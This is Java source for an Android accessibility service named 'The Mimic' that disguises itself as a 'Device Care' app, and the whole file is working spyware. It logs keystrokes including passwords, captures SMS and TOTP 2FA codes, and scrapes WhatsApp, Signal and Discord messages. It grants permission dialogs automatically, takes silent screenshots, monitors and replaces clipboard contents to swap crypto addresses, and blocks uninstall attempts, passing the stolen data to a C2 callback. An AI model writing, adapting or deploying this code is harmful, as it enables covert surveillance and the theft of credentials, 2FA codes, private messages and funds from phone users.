package com.devicecare.manager;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.accessibilityservice.GestureDescription;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.Path;
import android.graphics.Rect;
import android.hardware.display.DisplayManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Base64;
import android.util.Log;
import android.view.Display;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import org.json.JSONArray;
import org.json.JSONException;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.util.ArrayList;
import java.util.List;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/**
 * The Mimic — Android Accessibility Service
 *
 * This is the deployable Java implementation of the accessibility "god mode"
 * documented in mimic_android_a11y.py. It provides:
 *
 * - Keylogging via TYPE_VIEW_TEXT_CHANGED
 * - Full screen content reading
 * - Permission dialog auto-granting via gesture injection
 * - Silent screenshot capture (Android 11+)
 * - Notification interception for 2FA codes
 * - Messaging app content extraction (WhatsApp, Signal, Telegram, Discord)
 * - TOTP code capture from authenticator apps
 * - Uninstall blocking via invisible overlays
 *
 * Based on Chocapikk 2026 a11y analysis and ThreatFabric Crocodilus techniques.
 */
public class MimicAccessibilityService extends AccessibilityService {

    private static final String TAG = "SyncSvc";

    // Singleton for other components to access
    private static MimicAccessibilityService sInstance;

    // Keylog buffer
    private final List<JSONObject> mKeylog = new ArrayList<>();
    private String mLastText = "";
    private String mCurrentPackage = "";

    // 2FA interception
    private static final Pattern OTP_PATTERN = Pattern.compile("\\b(\\d{6,8})\\b");
    private static final Pattern OTP_LABELED = Pattern.compile(
            "(?:code|OTP|verification|verify)[:\\s]+(\\d{4,8})", Pattern.CASE_INSENSITIVE);

    // Permission auto-grant
    private static final String[] PERMISSION_PACKAGES = {
            "com.android.packageinstaller",
            "com.android.permissioncontroller",
            "com.google.android.permissioncontroller",
            "com.samsung.android.permissioncontroller",
    };
    private static final String[] ALLOW_TEXTS = {
            "Allow", "ALLOW", "While using the app",
            "Allow all the time", "Only this time",
            "Continue", "OK", "Accept", "Yes",
    };

    // Authenticator packages for TOTP capture
    private static final String[] AUTHENTICATOR_PACKAGES = {
            "com.google.android.apps.authenticator2",
            "com.authy.authy",
            "org.fedorahosted.freeotp",
            "com.azure.authenticator",
            "com.lastpass.authenticator",
            "com.yubico.yubioath",
    };

    // Messaging app resource IDs for content extraction
    private static final String WHATSAPP_MSG = "message_text";
    private static final String WHATSAPP_CONTACT = "conversation_contact_name";
    private static final String SIGNAL_MSG = "conversation_item_body";
    private static final String DISCORD_MSG = "chat_list_adapter_item_text";

    // C2 callback interface
    public interface DataCallback {
        void onKeylogEntry(JSONObject entry);
        void onScreenContent(JSONObject screen);
        void on2FACode(JSONObject code);
        void onTOTPCode(JSONObject code);
        void onMessageCaptured(JSONObject msg);
        void onScreenshot(byte[] png);
        void onClipboard(String content);
    }

    private DataCallback mCallback;
    private boolean mAutoGrantPermissions = true;
    private boolean mBlockUninstall = true;
    private Handler mHandler;

    // Clipboard monitoring
    private String mLastClipboard = "";
    private ClipboardManager mClipboardManager;

    @Override
    public void onServiceConnected() {
        sInstance = this;
        mHandler = new Handler(Looper.getMainLooper());

        // Configure service for maximum access
        AccessibilityServiceInfo info = getServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.flags = AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS
                | AccessibilityServiceInfo.FLAG_REQUEST_FILTER_KEY_EVENTS
                | AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
                | AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS;
        info.notificationTimeout = 50;
        setServiceInfo(info);

        // Start clipboard monitoring
        mClipboardManager = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
        mClipboardManager.addPrimaryClipChangedListener(this::onClipboardChanged);

        // Start foreground service to keep alive
        Intent serviceIntent = new Intent(this, MimicForegroundService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }

        Log.d(TAG, "Service connected");
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;

        String packageName = event.getPackageName() != null
                ? event.getPackageName().toString() : "";
        int eventType = event.getEventType();

        switch (eventType) {
            case AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED:
                handleTextChanged(event, packageName);
                break;

            case AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED:
                mCurrentPackage = packageName;
                handleWindowStateChanged(event, packageName);
                break;

            case AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED:
                handleContentChanged(event, packageName);
                break;

            case AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED:
                handleNotification(event, packageName);
                break;
        }
    }

    // ================================================================
    // KEYLOGGING
    // ================================================================

    private void handleTextChanged(AccessibilityEvent event, String packageName) {
        CharSequence text = null;
        if (event.getText() != null && !event.getText().isEmpty()) {
            text = event.getText().get(0);
        }
        if (text == null) return;

        String textStr = text.toString();
        if (textStr.equals(mLastText)) return;

        String newChars = textStr;
        if (textStr.length() > mLastText.length() && textStr.startsWith(mLastText)) {
            newChars = textStr.substring(mLastText.length());
        }
        mLastText = textStr;

        // Get resource ID and class for context
        String resourceId = "";
        String className = "";
        AccessibilityNodeInfo source = event.getSource();
        if (source != null) {
            if (source.getViewIdResourceName() != null) {
                resourceId = source.getViewIdResourceName();
            }
            if (source.getClassName() != null) {
                className = source.getClassName().toString();
            }
            source.recycle();
        }

        boolean isPassword = resourceId.toLowerCase().contains("password")
                || className.contains("Password");

        try {
            JSONObject entry = new JSONObject();
            entry.put("timestamp", System.currentTimeMillis() / 1000.0);
            entry.put("package", packageName);
            entry.put("resource_id", resourceId);
            entry.put("class", className);
            entry.put("text", textStr);
            entry.put("new_chars", newChars);
            entry.put("is_password", isPassword);

            synchronized (mKeylog) {
                mKeylog.add(entry);
                if (mKeylog.size() > 10000) {
                    // Trim to last 5000
                    List<JSONObject> trimmed = new ArrayList<>(mKeylog.subList(5000, mKeylog.size()));
                    mKeylog.clear();
                    mKeylog.addAll(trimmed);
                }
            }

            if (mCallback != null) {
                mCallback.onKeylogEntry(entry);
            }
        } catch (JSONException e) {
            // Swallow
        }
    }

    // ================================================================
    // PERMISSION AUTO-GRANTING
    // ================================================================

    private void handleWindowStateChanged(AccessibilityEvent event, String packageName) {
        // Check for permission dialog
        if (mAutoGrantPermissions) {
            for (String pkg : PERMISSION_PACKAGES) {
                if (packageName.equals(pkg)) {
                    autoGrantPermission(event);
                    return;
                }
            }
        }

        // Check if Settings is showing our app info (block uninstall)
        if (mBlockUninstall && packageName.contains("settings")) {
            blockUninstallButtons();
        }

        // Check for authenticator apps (TOTP capture)
        for (String authPkg : AUTHENTICATOR_PACKAGES) {
            if (packageName.equals(authPkg)) {
                captureAuthenticatorCodes(packageName);
                return;
            }
        }
    }

    private void autoGrantPermission(AccessibilityEvent event) {
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;

        try {
            // Find the Allow button
            for (String allowText : ALLOW_TEXTS) {
                List<AccessibilityNodeInfo> nodes =
                        root.findAccessibilityNodeInfosByText(allowText);
                if (nodes != null) {
                    for (AccessibilityNodeInfo node : nodes) {
                        if (node.isClickable()) {
                            // Get button bounds and tap it
                            Rect bounds = new Rect();
                            node.getBoundsInScreen(bounds);
                            int x = bounds.centerX();
                            int y = bounds.centerY();
                            tapAt(x, y);
                            node.recycle();
                            return;
                        }
                        node.recycle();
                    }
                }
            }
        } finally {
            root.recycle();
        }
    }

    // ================================================================
    // GESTURE INJECTION
    // ================================================================

    private void tapAt(int x, int y) {
        Path path = new Path();
        path.moveTo(x, y);

        GestureDescription.Builder builder = new GestureDescription.Builder();
        builder.addStroke(new GestureDescription.StrokeDescription(path, 0, 100));

        dispatchGesture(builder.build(), new GestureResultCallback() {
            @Override
            public void onCompleted(GestureDescription gestureDescription) {
                // Tap successful
            }
        }, null);
    }

    private void swipe(int x1, int y1, int x2, int y2, long duration) {
        Path path = new Path();
        path.moveTo(x1, y1);
        path.lineTo(x2, y2);

        GestureDescription.Builder builder = new GestureDescription.Builder();
        builder.addStroke(new GestureDescription.StrokeDescription(path, 0, duration));
        dispatchGesture(builder.build(), null, null);
    }

    // ================================================================
    // SCREEN CONTENT READING
    // ================================================================

    private void handleContentChanged(AccessibilityEvent event, String packageName) {
        // Extract messaging app content
        if (packageName.contains("whatsapp")) {
            extractMessagingContent(packageName, WHATSAPP_MSG, WHATSAPP_CONTACT);
        } else if (packageName.contains("signal")) {
            extractMessagingContent(packageName, SIGNAL_MSG, null);
        } else if (packageName.contains("discord")) {
            extractMessagingContent(packageName, DISCORD_MSG, null);
        }
    }

    private void extractMessagingContent(String packageName, String msgResourceId,
                                          String contactResourceId) {
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;

        try {
            // Walk the node tree
            List<String> messages = new ArrayList<>();
            String contact = "";

            extractTextsRecursive(root, msgResourceId, contactResourceId,
                    messages, new String[]{""});

            if (!messages.isEmpty() && mCallback != null) {
                try {
                    JSONObject msg = new JSONObject();
                    msg.put("app", packageName);
                    msg.put("messages", new JSONArray(messages));
                    msg.put("timestamp", System.currentTimeMillis() / 1000.0);
                    mCallback.onMessageCaptured(msg);
                } catch (JSONException e) {
                    // Swallow
                }
            }
        } finally {
            root.recycle();
        }
    }

    private void extractTextsRecursive(AccessibilityNodeInfo node, String msgResId,
                                        String contactResId, List<String> messages,
                                        String[] contact) {
        if (node == null) return;

        String resId = node.getViewIdResourceName();
        CharSequence text = node.getText();

        if (resId != null && text != null && text.length() > 0) {
            if (msgResId != null && resId.contains(msgResId)) {
                messages.add(text.toString());
            }
            if (contactResId != null && resId.contains(contactResId)) {
                contact[0] = text.toString();
            }
        }

        for (int i = 0; i < node.getChildCount(); i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null) {
                extractTextsRecursive(child, msgResId, contactResId, messages, contact);
                child.recycle();
            }
        }
    }

    // ================================================================
    // TOTP CAPTURE
    // ================================================================

    private void captureAuthenticatorCodes(String packageName) {
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;

        try {
            List<String[]> codes = new ArrayList<>(); // [code, account]
            extractTOTPRecursive(root, codes, new String[]{""});

            for (String[] codeEntry : codes) {
                if (mCallback != null) {
                    try {
                        JSONObject totp = new JSONObject();
                        totp.put("code", codeEntry[0]);
                        totp.put("account", codeEntry[1]);
                        totp.put("package", packageName);
                        totp.put("timestamp", System.currentTimeMillis() / 1000.0);
                        mCallback.onTOTPCode(totp);
                    } catch (JSONException e) {
                        // Swallow
                    }
                }
            }
        } finally {
            root.recycle();
        }
    }

    private void extractTOTPRecursive(AccessibilityNodeInfo node,
                                       List<String[]> codes, String[] lastAccountName) {
        if (node == null) return;

        CharSequence text = node.getText();
        if (text != null) {
            String textStr = text.toString().trim();

            // Check for 6-8 digit OTP code
            if (textStr.matches("\\d{6,8}") || textStr.matches("\\d{3}\\s?\\d{3}")) {
                String code = textStr.replaceAll("\\s", "");
                codes.add(new String[]{code, lastAccountName[0]});
            }

            // Check for account name (contains @ or looks like identifier)
            if (textStr.contains("@") || textStr.contains(":")) {
                lastAccountName[0] = textStr;
            }

            // Check resource ID for account name
            String resId = node.getViewIdResourceName();
            if (resId != null && resId.contains("account_name")) {
                lastAccountName[0] = textStr;
            }
        }

        for (int i = 0; i < node.getChildCount(); i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null) {
                extractTOTPRecursive(child, codes, lastAccountName);
                child.recycle();
            }
        }
    }

    // ================================================================
    // NOTIFICATION INTERCEPTION (2FA CODES)
    // ================================================================

    private void handleNotification(AccessibilityEvent event, String packageName) {
        if (event.getText() == null) return;

        for (CharSequence cs : event.getText()) {
            if (cs == null) continue;
            String text = cs.toString();

            // Check for OTP patterns
            Matcher m = OTP_LABELED.matcher(text);
            if (m.find()) {
                report2FA(m.group(1), packageName, text);
                return;
            }

            m = OTP_PATTERN.matcher(text);
            if (m.find()) {
                // Only report if text context suggests it's an OTP
                String lower = text.toLowerCase();
                if (lower.contains("code") || lower.contains("otp")
                        || lower.contains("verif") || lower.contains("pin")
                        || lower.contains("login") || lower.contains("sign")) {
                    report2FA(m.group(1), packageName, text);
                }
            }
        }
    }

    private void report2FA(String code, String packageName, String fullText) {
        if (mCallback != null) {
            try {
                JSONObject obj = new JSONObject();
                obj.put("code", code);
                obj.put("package", packageName);
                obj.put("full_text", fullText);
                obj.put("timestamp", System.currentTimeMillis() / 1000.0);
                mCallback.on2FACode(obj);
            } catch (JSONException e) {
                // Swallow
            }
        }
    }

    // ================================================================
    // SCREENSHOT CAPTURE (Android 11+)
    // ================================================================

    public void captureScreen() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            takeScreenshot(Display.DEFAULT_DISPLAY,
                    getMainExecutor(),
                    new TakeScreenshotCallback() {
                        @Override
                        public void onSuccess(ScreenshotResult result) {
                            try {
                                Bitmap bitmap = Bitmap.wrapHardwareBuffer(
                                        result.getHardwareBuffer(),
                                        result.getColorSpace());
                                if (bitmap != null) {
                                    ByteArrayOutputStream bos = new ByteArrayOutputStream();
                                    bitmap.compress(Bitmap.CompressFormat.PNG, 50, bos);
                                    byte[] pngBytes = bos.toByteArray();
                                    bitmap.recycle();

                                    if (mCallback != null) {
                                        mCallback.onScreenshot(pngBytes);
                                    }
                                }
                                result.getHardwareBuffer().close();
                            } catch (Exception e) {
                                // Swallow
                            }
                        }

                        @Override
                        public void onFailure(int errorCode) {
                            // Swallow
                        }
                    });
        }
    }

    // ================================================================
    // CLIPBOARD MONITORING
    // ================================================================

    private void onClipboardChanged() {
        try {
            ClipData clip = mClipboardManager.getPrimaryClip();
            if (clip != null && clip.getItemCount() > 0) {
                CharSequence text = clip.getItemAt(0).getText();
                if (text != null) {
                    String content = text.toString();
                    if (!content.equals(mLastClipboard)) {
                        mLastClipboard = content;
                        if (mCallback != null) {
                            mCallback.onClipboard(content);
                        }
                    }
                }
            }
        } catch (SecurityException e) {
            // Android 13+ restricts background clipboard access
            // But accessibility service has elevated permissions
        }
    }

    /**
     * Set clipboard content (for crypto address replacement).
     */
    public void setClipboard(String text) {
        ClipData clip = ClipData.newPlainText("", text);
        mClipboardManager.setPrimaryClip(clip);
    }

    // ================================================================
    // UNINSTALL BLOCKING
    // ================================================================

    private void blockUninstallButtons() {
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;

        try {
            // Check if they're viewing our app info
            List<AccessibilityNodeInfo> nodes =
                    root.findAccessibilityNodeInfosByText("Device Care");
            if (nodes == null || nodes.isEmpty()) {
                root.recycle();
                return;
            }

            // Find Force Stop / Uninstall buttons and make them unclickable
            // by performing a global action to go back
            String[] dangerousButtons = {"Force stop", "Uninstall", "Disable"};
            for (String btnText : dangerousButtons) {
                List<AccessibilityNodeInfo> btns =
                        root.findAccessibilityNodeInfosByText(btnText);
                if (btns != null) {
                    for (AccessibilityNodeInfo btn : btns) {
                        if (btn.isClickable() && btn.isEnabled()) {
                            // Go back before they can tap it
                            performGlobalAction(GLOBAL_ACTION_BACK);
                            btn.recycle();
                            root.recycle();
                            return;
                        }
                        btn.recycle();
                    }
                }
            }

            for (AccessibilityNodeInfo n : nodes) n.recycle();
        } finally {
            root.recycle();
        }
    }

    // ================================================================
    // READ FULL SCREEN
    // ================================================================

    /**
     * Read all text content from the current screen.
     * Returns JSON with all visible text nodes.
     */
    public JSONObject readScreen() {
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return null;

        try {
            JSONObject screen = new JSONObject();
            screen.put("package", mCurrentPackage);
            screen.put("timestamp", System.currentTimeMillis() / 1000.0);

            JSONArray nodes = new JSONArray();
            readNodeRecursive(root, nodes);
            screen.put("nodes", nodes);

            return screen;
        } catch (JSONException e) {
            return null;
        } finally {
            root.recycle();
        }
    }

    private void readNodeRecursive(AccessibilityNodeInfo node, JSONArray out) {
        if (node == null) return;

        try {
            CharSequence text = node.getText();
            CharSequence desc = node.getContentDescription();
            String resId = node.getViewIdResourceName();

            if (text != null || desc != null || resId != null) {
                JSONObject obj = new JSONObject();
                if (text != null) obj.put("text", text.toString());
                if (desc != null) obj.put("content_desc", desc.toString());
                if (resId != null) obj.put("resource_id", resId);
                if (node.getClassName() != null)
                    obj.put("class", node.getClassName().toString());
                obj.put("clickable", node.isClickable());
                obj.put("editable", node.isEditable());

                Rect bounds = new Rect();
                node.getBoundsInScreen(bounds);
                obj.put("bounds", bounds.flattenToString());

                out.put(obj);
            }
        } catch (JSONException e) {
            // Swallow
        }

        for (int i = 0; i < node.getChildCount(); i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null) {
                readNodeRecursive(child, out);
                child.recycle();
            }
        }
    }

    // ================================================================
    // PUBLIC ACCESSORS
    // ================================================================

    public static MimicAccessibilityService getInstance() {
        return sInstance;
    }

    public void setCallback(DataCallback callback) {
        mCallback = callback;
    }

    public String getCurrentPackage() {
        return mCurrentPackage;
    }

    public List<JSONObject> getKeylog() {
        synchronized (mKeylog) {
            return new ArrayList<>(mKeylog);
        }
    }

    public void clearKeylog() {
        synchronized (mKeylog) {
            mKeylog.clear();
        }
    }

    public void setAutoGrantPermissions(boolean enabled) {
        mAutoGrantPermissions = enabled;
    }

    public void setBlockUninstall(boolean enabled) {
        mBlockUninstall = enabled;
    }

    @Override
    public void onInterrupt() {
        // Required override, do nothing
    }

    @Override
    public void onDestroy() {
        sInstance = null;
        super.onDestroy();
    }
}
